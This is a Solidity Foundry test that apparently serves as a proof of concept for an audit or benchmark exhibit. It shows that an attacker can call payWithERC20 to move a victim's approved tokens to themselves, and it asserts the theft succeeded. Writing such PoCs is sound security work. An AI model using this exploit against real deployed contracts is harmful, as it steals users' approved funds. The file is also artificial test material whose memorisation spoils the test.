// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_277_L09_r1 is ExhibitHarness {
    address constant VICTIM = address(0xBEEF);
    address constant ATTACKER = address(0xCAFE);
    uint256 constant AMOUNT = 100e18;

    function _setup() private {
        blueprint.addPaymentAddress(address(mockToken));
        blueprint.setCreateAgentTokenCost(address(mockToken), AMOUNT);
        mockToken.mint(VICTIM, 1000e18);
        vm.prank(VICTIM);
        mockToken.approve(address(blueprint), 1000e18);
    }

    function exploit() internal override {
        _victim(VICTIM);
        _attacker(ATTACKER);
        _impact("token_decimals", 18);

        _setup();

        uint256 victimBefore = mockToken.balanceOf(VICTIM);
        uint256 attackerBefore = mockToken.balanceOf(ATTACKER);

        vm.prank(ATTACKER);
        blueprint.payWithERC20(address(mockToken), AMOUNT, VICTIM, ATTACKER);

        uint256 victimAfter = mockToken.balanceOf(VICTIM);
        uint256 attackerAfter = mockToken.balanceOf(ATTACKER);

        assertEq(victimBefore - victimAfter, AMOUNT, "victim did not lose funds");
        assertEq(attackerAfter - attackerBefore, AMOUNT, "attacker did not gain funds");
    }
}
